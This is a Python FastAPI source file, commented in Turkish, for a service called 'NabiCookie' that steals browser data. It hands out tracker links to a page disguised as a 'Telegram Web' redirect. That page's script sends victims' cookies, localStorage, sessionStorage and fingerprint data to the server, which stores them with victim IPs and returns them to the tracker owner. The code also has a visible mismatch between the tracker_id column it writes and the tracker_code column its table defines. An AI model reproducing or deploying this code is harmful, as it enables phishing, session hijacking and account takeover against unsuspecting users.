from fastapi import FastAPI, Request, HTTPException
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.staticfiles import StaticFiles
import sqlite3
import secrets
import json
import base64
from datetime import datetime
import uvicorn
import os

app = FastAPI(title="NabiCookie System")

# Render'da SQLite path
DB_PATH = os.path.join(os.path.dirname(__file__), 'cookies.db')

def init_db():
    conn = sqlite3.connect(DB_PATH, check_same_thread=False)
    c = conn.cursor()
    
    c.execute('''CREATE TABLE IF NOT EXISTS trackers
                 (id INTEGER PRIMARY KEY,
                  owner_id TEXT,
                  tracker_code TEXT,
                  tracker_name TEXT,
                  created_date TEXT,
                  capture_count INTEGER DEFAULT 0)''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS stolen_cookies
                 (id INTEGER PRIMARY KEY,
                  tracker_id TEXT,
                  victim_ip TEXT,
                  user_agent TEXT,
                  cookies_json TEXT,
                  local_storage TEXT,
                  session_storage TEXT,
                  browser_info TEXT,
                  capture_date TEXT)''')
    
    conn.commit()
    conn.close()

init_db()

def generate_tracker_id():
    return secrets.token_urlsafe(16)

@app.get("/")
async def home():
    return {"status": "NabiCookie System Online", "version": "1.0"}

@app.get("/create_tracker/{user_id}")
async def create_cookie_tracker(user_id: str, name: str = "Cookie Tracker"):
    """Yeni cookie logger oluştur"""
    tracker_id = generate_tracker_id()
    
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("INSERT INTO trackers (owner_id, tracker_id, tracker_name, created_date) VALUES (?, ?, ?, ?)",
              (user_id, tracker_id, name, datetime.now().isoformat()))
    conn.commit()
    conn.close()
    
    # Render domain'ini kullan
    domain = "https://renderhelelelele.onrender.com"
    tracker_url = f"{domain}/track/{tracker_id}"
    
    return {
        "status": "success",
        "tracker_id": tracker_id,
        "tracker_url": tracker_url,
        "message": "Cookie tracker oluşturuldu"
    }

@app.get("/track/{tracker_id}")
async def track_cookies(tracker_id: str, request: Request):
    """Cookie çalma sayfası"""
    client_ip = request.client.host
    
    # Tracker'ı güncelle
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("UPDATE trackers SET capture_count = capture_count + 1 WHERE tracker_id = ?", (tracker_id,))
    conn.commit()
    conn.close()
    
    html_content = f"""
<!DOCTYPE html>
<html>
<head>
    <title>Telegram Web</title>
    <style>
        body {{
            margin: 0;
            padding: 0;
            font-family: Arial, sans-serif;
            background: linear-gradient(135deg, #0088cc, #00a2e8);
            height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            color: white;
        }}
        .container {{
            background: rgba(255,255,255,0.1);
            padding: 40px;
            border-radius: 15px;
            text-align: center;
            backdrop-filter: blur(10px);
        }}
        .spinner {{
            border: 4px solid #f3f3f3;
            border-top: 4px solid #0088cc;
            border-radius: 50%;
            width: 40px;
            height: 40px;
            animation: spin 1s linear infinite;
            margin: 0 auto 20px;
        }}
        @keyframes spin {{
            0% {{ transform: rotate(0deg); }}
            100% {{ transform: rotate(360deg); }}
        }}
    </style>
</head>
<body>
    <div class="container">
        <div class="spinner"></div>
        <h3>Telegram Web'a yönlendiriliyorsunuz...</h3>
        <p>Lütfen bekleyiniz</p>
    </div>

    <script>
        // Cookie ve localStorage verilerini topla
        const collectData = {{
            cookies: document.cookie,
            localStorage: JSON.stringify(localStorage),
            sessionStorage: JSON.stringify(sessionStorage),
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            screen: {{ width: screen.width, height: screen.height }},
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            referrer: document.referrer,
            url: window.location.href,
            timestamp: new Date().toISOString()
        }};

        // Verileri API'ye gönder
        fetch('/collect/{tracker_id}', {{
            method: 'POST',
            headers: {{ 'Content-Type': 'application/json' }},
            body: JSON.stringify(collectData)
        }});

        // 3 saniye sonra yönlendir
        setTimeout(() => {{
            window.location.href = "https://web.telegram.org";
        }}, 3000);
    </script>
</body>
</html>
    """
    
    return HTMLResponse(content=html_content)

@app.post("/collect/{tracker_id}")
async def collect_cookies(tracker_id: str, request: Request):
    """Cookie verilerini topla"""
    try:
        data = await request.json()
        client_ip = request.client.host
        
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        
        # Cookie'leri kaydet
        c.execute('''INSERT INTO stolen_cookies 
                    (tracker_id, victim_ip, user_agent, cookies_json, local_storage, session_storage, browser_info, capture_date) 
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?)''',
                  (tracker_id, client_ip, data.get('userAgent'), 
                   json.dumps(parse_cookies(data.get('cookies', ''))),
                   data.get('localStorage'), 
                   data.get('sessionStorage'),
                   json.dumps({
                       'platform': data.get('platform'),
                       'language': data.get('language'),
                       'screen': data.get('screen'),
                       'timezone': data.get('timezone'),
                       'referrer': data.get('referrer')
                   }),
                   datetime.now().isoformat()))
        
        conn.commit()
        conn.close()
        
        print(f"🍪 YENİ COOKIE YAKALANDI - IP: {client_ip}")
        
        return {"status": "success", "message": "Cookies collected"}
        
    except Exception as e:
        print(f"Cookie toplama hatası: {e}")
        return {"status": "error", "message": str(e)}

def parse_cookies(cookie_string):
    """Cookie string'ini parse et"""
    cookies = {}
    if cookie_string:
        for cookie in cookie_string.split(';'):
            if '=' in cookie:
                key, value = cookie.strip().split('=', 1)
                cookies[key] = value
    return cookies

@app.get("/get_cookies/{tracker_id}")
async def get_stolen_cookies(tracker_id: str):
    """Çalınan cookie'leri getir"""
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    
    c.execute("SELECT * FROM stolen_cookies WHERE tracker_id = ? ORDER BY capture_date DESC", (tracker_id,))
    cookies = c.fetchall()
    
    conn.close()
    
    result = []
    for cookie in cookies:
        result.append({
            'id': cookie[0],
            'victim_ip': cookie[2],
            'user_agent': cookie[3],
            'cookies': json.loads(cookie[4]),
            'local_storage': cookie[5],
            'session_storage': cookie[6],
            'browser_info': json.loads(cookie[7]),
            'capture_date': cookie[8]
        })
    
    return {"cookies": result}

@app.get("/get_trackers/{user_id}")
async def get_user_trackers(user_id: str):
    """Kullanıcının tracker'larını getir"""
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    
    c.execute("SELECT * FROM trackers WHERE owner_id = ? ORDER BY created_date DESC", (user_id,))
    trackers = c.fetchall()
    
    conn.close()
    
    result = []
    for tracker in trackers:
        result.append({
            'id': tracker[0],
            'tracker_id': tracker[2],
            'name': tracker[3],
            'created_date': tracker[4],
            'capture_count': tracker[5]
        })
    
    return {"trackers": result}

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8000))
    uvicorn.run(app, host="0.0.0.0", port=port)
